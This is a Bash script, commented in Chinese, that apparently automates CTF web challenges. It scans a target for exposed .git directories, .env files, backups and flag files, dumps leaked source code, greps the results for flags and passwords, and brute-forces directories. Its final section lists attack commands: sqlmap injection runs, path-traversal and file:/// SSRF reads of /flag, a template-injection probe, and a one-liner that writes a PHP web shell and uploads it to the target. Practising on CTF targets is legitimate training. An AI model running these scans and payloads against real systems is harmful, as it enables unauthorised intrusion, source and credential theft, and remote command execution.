#!/bin/bash
# ==============================================================
#  CTF Web Recon + Flag Hunter   v2
#  usage: ./scan.sh http://target      (只读侦测，不改目标)
#  设计目标：跑完一趟，尽量把 flag 直接打出来
# ==============================================================
if [ -z "$1" ]; then echo "usage: ./scan.sh http://target"; exit 1; fi
T="${1%/}"
THOST=$(printf '%s' "$T" | sed -E 's#^https?://([^/:]+).*#\1#')

# ---------- 代理：只给外网用，目标本身永远直连 ----------
export no_proxy="localhost,127.0.0.1,::1,127.0.0.0/8,192.168.0.0/16,10.0.0.0/8,172.16.0.0/12,$THOST"
export NO_PROXY="$no_proxy"
PX=""; FFUF_X=()
if timeout 2 bash -c 'echo > /dev/tcp/192.168.230.1/7897' 2>/dev/null; then
  export http_proxy="http://192.168.230.1:7897"
  export https_proxy="$http_proxy"
  PX="--proxy ${http_proxy#http://}"
  FFUF_X=(-x "$http_proxy")
  echo "[+] proxy for external -> $http_proxy   (target $THOST 直连)"
fi

# ---------- flag 收集器 ----------
FLAGS=""
RESULTS=""     # 每行：flag|漏洞类型|来源URL
found_flag() {   # $1=来源  $2=内容  $3=漏洞类型
  local got vt
  got=$(printf '%s' "$2" | tr -d '\000' | grep -oE 'flag\{[^}]{1,120}\}' | sort -u)
  [ -z "$got" ] && return 1
  vt="${3:-未判定}"
  echo "  🎯 FLAG  来自 $1"
  echo "     类型: $vt"
  printf '%s\n' "$got" | sed 's/^/       /'
  while IFS= read -r g; do
    [ -n "$g" ] && RESULTS="${RESULTS}${g}|${vt}|${1}"$'\n'
  done <<< "$got"
  FLAGS="${FLAGS}${got}"$'\n'
  return 0
}
# 按文件名推断这属于哪类漏洞
vuln_of() {   # $1=文件名
  case "$1" in
    .git/*)                     echo "源码泄露 · .git 目录可访问（可克隆出全部源码）" ;;
    *.zip|*.tar.gz|*.rar|*.7z)  echo "备份文件泄露 · 压缩包可下载（源码/数据备份）" ;;
    *.sql)                      echo "备份文件泄露 · 数据库导出文件可下载" ;;
    *.bak|*.old|*.orig|*.save|*~|*.swp|*.swo|*.tmp)
                                echo "源码泄露 · 编辑器/备份文件残留" ;;
    .env|.env.bak|.env.swp|web.config|.htaccess)
                                echo "敏感信息泄露 · 配置文件可读（含密钥/口令）" ;;
    .DS_Store|.svn/*)           echo "敏感信息泄露 · 目录结构泄露" ;;
    phpinfo.php|info.php)       echo "敏感信息泄露 · phpinfo 暴露环境与路径" ;;
    flag|flag.*|f1ag.*|fllag.*|FLAG) echo "敏感信息泄露 · flag 文件直接可访问" ;;
    robots.txt)                 echo "信息泄露 · robots.txt 暴露隐藏路径" ;;
    admin.php|login.php|upload.php|test.php|shell.php|1.php)
                                echo "功能/后台入口暴露 · 未授权可直接访问" ;;
    *)                          echo "敏感信息泄露 · 敏感文件可直接访问" ;;
  esac
}
fetch() { curl -sk --max-time 8 "$1" 2>/dev/null | tr -d '\000'; }
# 判断是不是二进制（stripping 掉可见字符后还有东西 = 二进制）
is_binary() {
  printf '%s' "$1" | tr -d '\000' | LC_ALL=C tr -d '[:print:]\n\t\r' | head -c 1 | grep -q .
}
peek() {   # $1=内容 $2=字节数
  if is_binary "$1"; then
    echo "       (二进制文件，内容已跳过)"
  else
    printf '%s' "$1" | tr -d '\000' | head -c "${2:-150}" | sed 's/^/       | /'; echo ""
  fi
}
is_fake() {   # $1=内容 $2=字节数 —— 判断是不是「假 200」
  if [ -n "$FAKE_SIZE" ] && [ "$2" = "$FAKE_SIZE" ]; then return 0; fi
  if [ "$(printf '%s' "$1" | md5sum | cut -d' ' -f1)" = \
       "$(printf '%s' "$HOME_HTML" | md5sum | cut -d' ' -f1)" ]; then return 0; fi
  return 1
}

echo "=============================================================="
echo " TARGET : $T"
echo " TIME   : $(date '+%F %T')"
echo "=============================================================="

echo ""
echo "===== [1] HEADERS + BODY ====="
curl -sk -i --max-time 12 "$T/" 2>&1 | head -22

echo ""
echo "===== [2] TITLE ====="
HOME_HTML=$(fetch "$T/")
printf '%s' "$HOME_HTML" | grep -oiP '(?<=<title>).*?(?=</title>)' | head -3

# ---------- 探测"假 200" ----------
# php -S / SPA / 404 重写会对任意路径返回同一页 → 会让下面每段都刷满假阳性
HOME_SIZE=$(printf '%s' "$HOME_HTML" | wc -c)
FAKE_SIZE=$(curl -sk -o /dev/null -w "%{size_download}" --max-time 6 "$T/no-such-$RANDOM$RANDOM" 2>/dev/null)
case "$FAKE_SIZE" in ""|0) FAKE_SIZE="" ;; esac
if [ -n "$FAKE_SIZE" ]; then
  echo ""
  echo "  [i] 检测到「假 200」：任意路径都返回 ${FAKE_SIZE}B —— 后面会自动过滤这种响应"
else
  echo ""
  echo "  [i] 未检测到假 200，按真实响应判断"
fi

echo ""
echo "===== [3] FINGERPRINT ====="
timeout 45 whatweb $PX -a 1 --no-errors "$T" 2>/dev/null | head -3

# ==============================================================
echo ""
echo "===== [4] 敏感文件（命中即打印内容 + 提 flag）====="
FILES="robots.txt .git/HEAD .git/config .env .env.bak phpinfo.php info.php
admin.php flag.php flag.txt f1ag.txt flag login.php upload.php 1.php test.php shell.php
www.zip backup.zip src.zip www.tar.gz backup.tar.gz db.sql .DS_Store web.config
config.php.bak index.php.bak index.php~ index.php.swp .index.php.swp"
for f in $FILES; do
  r=$(curl -sk -o /dev/null -w "%{http_code}|%{size_download}" --max-time 5 "$T/$f" 2>/dev/null)
  c=${r%%|*}; sz=${r##*|}
  case "$c" in
    404|000|"") continue ;;
    200)
      body=$(fetch "$T/$f")
      bsz=$(printf '%s' "$body" | wc -c)
      if is_fake "$body" "$bsz"; then
        echo "  [skip] $f  (200 但是假页面，已过滤)"
        continue
      fi
      echo "  [FOUND] $f  HTTP 200  ${bsz}B"
      if ! found_flag "$T/$f" "$body" "$(vuln_of "$f")"; then
        peek "$body" 200
      fi
      # .git 标记
      [ "$f" = ".git/HEAD" ] && GIT_OK=1
      ;;
    *) echo "  [$c] $f  ${sz}B" ;;
  esac
done

# ==============================================================
echo ""
echo "===== [4b] 备份 / 源码后缀（精选清单，不跑笛卡尔积）====="
BAKS="index.php.bak index.php~ index.php.swp .index.php.swp index.php.old
config.php.bak config.php~ config.bak config.old db.sql database.sql backup.sql
www.zip backup.zip src.zip source.zip web.zip html.zip site.zip
www.tar.gz backup.tar.gz www.rar backup.rar
.env.bak .env.swp flag.php.bak flag.txt.bak login.php.bak admin.php.bak
upload.php.bak robots.txt.bak .DS_Store web.config .htaccess .svn/entries"
found_bak=0
for f in $BAKS; do
  read -r c sz < <(curl -sk -o /dev/null -w "%{http_code} %{size_download}" --max-time 4 "$T/$f" 2>/dev/null)
  case "$c" in
    404|000|"") continue ;;
  esac
  body=$(fetch "$T/$f")
  bsz=$(printf '%s' "$body" | wc -c)
  if is_fake "$body" "$bsz"; then continue; fi
  echo "  [FOUND] $f  HTTP $c  ${bsz}B"
  if ! found_flag "$T/$f" "$body" "$(vuln_of "$f")"; then
    peek "$body" 150
  fi
  found_bak=$((found_bak+1))
done
[ $found_bak -eq 0 ] && echo "  （无备份文件命中）"

# ==============================================================
if [ "$GIT_OK" = "1" ]; then
  echo ""
  echo "===== [4c] .git 泄露 → 自动 dump 源码 ====="
  DUMP="/tmp/gitdump_$(date +%s)"
  if command -v git-dumper >/dev/null 2>&1; then
    echo "  正在 dump（最多 120 秒）..."
    if timeout 120 git-dumper "$T/.git" "$DUMP" >/dev/null 2>&1; then
      echo "  ✅ 源码已倒到 $DUMP"
      echo "  --- 源码里搜 flag ---"
      SRC_FLAGS=$(grep -rhoE 'flag\{[^}]{1,120}\}' "$DUMP" 2>/dev/null | sort -u)
      if [ -n "$SRC_FLAGS" ]; then
        found_flag "已下载的源码 $DUMP" "$SRC_FLAGS" \
          "源码泄露 · .git 可克隆，源码里直接写着 flag"
      else
        echo "  （源码里没有 flag 字面量，flag 八成在数据库或运行时环境里）"
      fi
      echo "  --- 顺手看有无账号密码 ---"
      grep -rniE '(passwd|password|pass|pwd)\s*[=:]' "$DUMP" 2>/dev/null | head -8
    else
      echo "  ⚠️ git-dumper 失败（可能 .git 不完整），改手工看关键文件："
      for g in .git/config .git/logs/HEAD .git/packed-refs; do
        echo "  --- $g ---"; fetch "$T/$g" | head -12
      done
    fi
  else
    echo "  ⚠️ 没装 git-dumper，先手工看关键文件（装：pip3 install git-dumper）"
    for g in .git/config .git/logs/HEAD .git/packed-refs; do
      echo "  --- $g ---"; fetch "$T/$g" | head -12
    done
  fi
fi

# ==============================================================
echo ""
echo "===== [5] HINTS（关键词 + 注释）====="
printf '%s' "$HOME_HTML" | grep -oiE ".{0,30}(flag|todo|hint|admin|password|secret).{0,40}" | head -10
printf '%s' "$HOME_HTML" | grep -oE '<!--.{0,100}' | head -8
found_flag "首页 HTML" "$HOME_HTML" "信息泄露 · 页面源码/注释里写着 flag" || true

# ==============================================================
echo ""
echo "===== [6] 带参数的链接（下一步打这里）====="
LINKS=$(printf '%s' "$HOME_HTML" | grep -oE '(href|src|action)="[^"]*(\.php|\?)[^"]*"' | sed -E 's/^(href|src|action)="//; s/"$//' | sort -u)
printf '%s\n' "$LINKS" | head -25

# ==============================================================
echo ""
echo "===== [7] FLAG 路径直捣（一步到胃）====="
PATHS="/flag /flag.txt /f1ag.txt /fllag.txt /flag.php /flag/ /flag/flag /flag/flag.txt
/flag_is_here /fl4g /FLAG /flag.htm /flag.html /flag.json /flag.md
/vul/flag.txt /vul/flag.php /data/flag.txt /tmp/flag.txt /root/flag
/static/flag.txt /public/flag.txt /files/flag.txt /uploads/flag.txt
/index.php/flag /api/flag /admin/flag.txt /backup/flag.txt
/flag{ /secret.txt /key.txt /passwd /etc/passwd"
hit=0
for p in $PATHS; do
  c=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 "$T$p" 2>/dev/null)
  case "$c" in
    200)
      body=$(fetch "$T$p")
      bsz=$(printf '%s' "$body" | wc -c)
      if is_fake "$body" "$bsz"; then continue; fi
      echo "  [200] $p  ${bsz}B"
      if ! found_flag "$T$p" "$body" "敏感信息泄露 · flag 文件路径可直接访问"; then
        peek "$body" 120
      fi
      hit=$((hit+1))
      ;;
    30*|40*) : ;;
  esac
done
[ $hit -eq 0 ] && echo "  （常规 flag 路径全 404）"

# ==============================================================
echo ""
echo "===== [8] 目录爆破 ====="
WL=/usr/share/wordlists/dirb/common.txt
[ -f /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt ] && \
  WL=/usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
echo "  字典: $WL"
FFUF_FS=()
if [ -n "$FAKE_SIZE" ]; then
  FFUF_FS=(-fs "$FAKE_SIZE")
  echo "  过滤: 丢弃 ${FAKE_SIZE}B 的假页面"
fi
ffuf "${FFUF_X[@]}" -u "$T/FUZZ" -w "$WL" \
     -mc 200,301,302,401,403 "${FFUF_FS[@]}" -ac \
     -t 40 -rate 150 -timeout 6 -s 2>/dev/null | head -45

# ==============================================================
echo ""
echo "=============================================================="
UNIQ=$(printf '%s' "$RESULTS" | grep . | sort -u -t'|' -k1,1)
if [ -n "$UNIQ" ]; then
  echo " 🏁 本次自动抓到 $(printf '%s\n' "$UNIQ" | wc -l) 个不重复 flag"
  echo ""
  n=0
  printf '%s\n' "$UNIQ" | while IFS='|' read -r g t s; do
    n=$((n+1))
    echo "   ── flag #$n ──────────────────────────────"
    echo "   值    : $g"
    echo "   类型  : $t"
    echo "   来源  : $s"
    echo ""
  done
else
  echo " ⚠️ 没自动抓到 flag —— 这很正常，说明 flag 藏在漏洞后面"
  echo ""
  echo "    也就是说：这题的漏洞类型不在「敏感文件 / 源码泄露」这一类里，"
  echo "    需要你按下面的分支表打进去才能拿到。"
  echo "    常见对应关系："
  echo "      ?id= ?page=  ──→  SQL 注入      （sqlmap 拖库）"
  echo "      upload 页面   ──→  文件上传      （传马拿 shell）"
  echo "      ?file= ?path= ──→  文件包含/任意文件读取"
  echo "      ?url= ?site=  ──→  SSRF"
  echo "      ?name= ?cmd=  ──→  命令注入 / SSTI"
fi
echo "=============================================================="
echo ""
echo "===== 分支表 ====="
echo "   ?id= ?page= ?name=数字  ->  sqlmap -u \"$T/?id=1\" --batch --search -C flag --random-agent --delay=1"
echo "   抓了包（参数在 POST/Cookie/Header） ->"
echo "        sqlmap -r req.txt --batch --search -C flag --random-agent --delay=1"
echo "   ?file= ?path= ?page=      ->  curl -s \"$T/?file=/flag\"   （试 ../../../../flag）"
echo "   ?url= ?site= ?link=       ->  curl -s \"$T/?url=file:///flag\""
echo "   ?name= ?cmd= ?code=       ->  curl -s \"$T/?name={{7*7}}\""
echo "   upload 页面               ->  printf '<?php system(\$_GET[c]);?>' > /tmp/s.php && curl -F 'uploadfile=@/tmp/s.php' \"$T/upload.php\""
echo "   .git / .zip / .bak        ->  git-dumper / unzip ; grep -rn 'flag{' ."
echo ""
echo "   拿到 RCE 后找 flag："
echo "        grep -rn 'flag{' /var/www 2>/dev/null"
echo "        find / -iname '*flag*' -not -path '/proc/*' 2>/dev/null"
echo "        env"
echo "=============================================================="
